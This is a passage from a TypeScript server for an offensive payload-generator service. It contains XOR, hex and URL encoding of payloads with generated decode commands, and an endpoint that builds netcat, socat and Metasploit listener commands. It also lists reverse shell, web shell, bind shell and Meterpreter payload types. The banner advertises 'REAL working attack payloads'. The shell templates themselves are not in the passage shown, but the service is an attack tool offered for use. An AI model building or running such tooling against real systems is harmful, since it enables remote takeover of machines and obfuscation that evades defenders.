            case 'hex':
              result.encoded = hexEncode(payload);
              result.decodeCommand = `echo '${result.encoded}' | xxd -r -p`;
              break;
            case 'url':
            case 'urlencode':
              result.encoded = urlEncode(payload);
              result.decodeCommand = `python3 -c "import urllib.parse; print(urllib.parse.unquote('${result.encoded}'))"`;
              break;
            case 'double-url':
              result.encoded = doubleUrlEncode(payload);
              break;
            case 'xor':
              if (!xorKey) throw new Error('XOR encoding requires xorKey');
              const xorResult = xorEncode(payload, xorKey);
              result.encoded = xorResult.encoded;
              result.decoder = xorResult.decoder;
              break;
            default:
              throw new Error(`Unsupported encoding: ${encoding}`);
          }
          
          result.success = true;
        } catch (error: any) {
          result.success = false;
          result.error = error.message;
        }
        
        logger.info('Encoding applied', { encoding, payloadLength: payload.length });
        
        return middleware.createResponse(result, req);
      }
      
      // ==========================================
      // LISTENER COMMAND GENERATION
      // ==========================================
      if (path === '/api/listener/generate' && req.method === 'POST') {
        const body: ListenerRequest = await req.json();
        const { type, ip, port, ssl } = body;
        
        if (!type || !port) {
          return middleware.createResponse(
            { error: 'Missing required fields: type, port' },
            req,
            { status: 400 }
          );
        }
        
        const command = generateListenerCommand(type, ip || '0.0.0.0', port, ssl);
        
        return middleware.createResponse({
          success: true,
          listenerType: type,
          command,
          alternatives: Object.keys({
            nc: true, ncat: true, socat: true, metasploit: true
          }).filter(k => k !== type)
        }, req);
      }
      
      // ==========================================
      // GET AVAILABLE PAYLOAD TYPES
      // ==========================================
      if (path === '/api/types' && req.method === 'GET') {
        return middleware.createResponse({
          reverseShells: ['bash', 'python', 'perl', 'php', 'nc', 'powershell', 'ruby', 'nodejs', 'java', 'awk', 'socat'],
          webShells: ['php', 'asp', 'aspx', 'jsp', 'python'],
          bindShells: ['nc', 'python', 'php', 'perl', 'ruby', 'socat'],
          encodings: ['base64', 'hex', 'url', 'double-url', 'xor'],
          meterpreterPlatforms: ['windows', 'linux', 'python', 'php', 'android', 'osx']
        }, req);
      }
      
      // ==========================================
      // AUDIT LOG ENDPOINT
      // ==========================================
      if (path === '/api/audit/log' && req.method === 'GET') {
        return middleware.createResponse({
          totalOperations: operationLog.length,
          operations: operationLog.slice(-100), // Last 100 operations
          warning: 'Audit log for compliance and forensics'
        }, req);
      }
      
      // 404 Handler
      return middleware.createResponse({
        error: 'Not Found',
        availableEndpoints: [
          'GET /health',
          'GET /api/types',
          'POST /api/payload/reverse-shell',
          'POST /api/payload/web-shell',
          'POST /api/payload/bind-shell',
          'POST /api/payload/meterpreter',
          'POST /api/encode',
          'POST /api/listener/generate',
          'GET /api/audit/log'
        ]
      }, req, { status: 404 });
      
    } catch (error: any) {
      logger.error('Request processing failed', error, { path });
      return middleware.createResponse(
        { error: error.message || 'Internal server error' },
        req,
        { status: 500 }
      );
    }
  }
});

// ============================================================================
// STARTUP
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎯 SECURITI PAYLOAD GENERATOR (REAL)                       ║
║   ─────────────────────────────                               ║
║   Actual Attack Payload Generation                            ║
║                                                               ║
║   ⚠️  WARNING: Generates REAL working attack payloads!   ⚠️  ║
║   For AUTHORIZED security testing only!                       ║
║                                                               ║
║   Features:                                                   ║
║   • Real Reverse Shells (11 types)                            ║
║   • Real Web Shells (5 languages)                             ║
║   • Bind Shells (6 variants)                                  ║
║   • Meterpreter Templates                                     ║
║   • Real Encoding (Base64, Hex, XOR, etc.)                    ║
║   • Authentication Required                                   ║
║   • Full Audit Logging                                        ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Payload Generator service started', { port: PORT, mode: 'REAL' });

export { server };
